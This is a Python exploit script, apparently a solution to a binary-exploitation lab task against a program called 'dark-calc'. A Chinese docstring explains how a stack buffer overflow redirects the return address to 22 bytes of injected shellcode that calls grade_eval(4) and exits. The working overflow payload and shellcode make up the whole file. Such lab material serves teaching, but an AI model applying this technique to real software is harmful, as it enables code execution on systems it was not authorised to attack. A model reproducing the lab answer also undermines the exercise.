#!/usr/bin/env python3
"""Task 2: 把返回地址指向栈上自己编写的机器码，调用 `grade_eval(4)`。

`dark-calc` 的 `init_fixed_stack()` 在 `0x721000000000` 处 `mmap` 了一段
RWX 内存并把 `%rsp` 指向 `0x721000801000`，因此 `input()` 的栈帧每次运行
都落在同一地址：`expression` 位于 `0x721000800fd0`。

    [0x721000800fd0]  char expression[16]  <- 机器码
    [0x721000800fe0]  saved rbp
    [0x721000800fe8]  return address       <- 0x721000800fd0

这 22 字节机器码：

    push $4                      6a 04
    pop  %rdi                    5f               grade_eval 的第一个参数
    sub  $0x20,%rsp              48 83 ec 20      让 grade_eval 的栈帧落在缓冲区下方
    mov  $0x401a87,%eax          b8 87 1a 40 00
    call *%rax                   ff d0            grade_eval(4)
    xor  %edi,%edi               31 ff            exit(0)
    push $0x401880               68 80 18 40 00   exit@plt
    ret                          c3

`call` 之前 `%rsp` 为 `0x721000800fd0`（16 字节对齐），压入返回地址后
`grade_eval` 入口的栈对齐与正常调用一致，`printf` 不会因 `movaps` 崩溃；
`grade_eval` 的栈帧（含 canary）落在 `0x721000800fb0` 一带，不会踩掉
这二十来字节机器码。`grade_eval` 返回后落到 `xor %edi,%edi; push exit@plt; ret`，
以状态码 0 正常退出。
"""
import struct
import sys

RETURN_ADDRESS = 24  # expression[16] + saved rbp

EXPRESSION = 0x721000800FD0  # input() 的 char expression[16]
GRADE_EVAL = 0x401A87
EXIT_PLT = 0x401880

shellcode = bytes(
    [
        0x6A, 0x04,                    # push $4
        0x5F,                          # pop %rdi
        0x48, 0x83, 0xEC, 0x20,        # sub $0x20,%rsp
        0xB8, 0x87, 0x1A, 0x40, 0x00,  # mov $grade_eval,%eax
        0xFF, 0xD0,                    # call *%rax
        0x31, 0xFF,                    # xor %edi,%edi
        0x68, 0x80, 0x18, 0x40, 0x00,  # push $exit@plt
        0xC3,                          # ret
    ]
)
assert len(shellcode) <= RETURN_ADDRESS

payload = shellcode
payload += b"\x90" * (RETURN_ADDRESS - len(shellcode))  # 其余为 saved rbp 与填充
payload += struct.pack("<Q", EXPRESSION)                # input() 的返回地址

sys.stdout.buffer.write(payload)
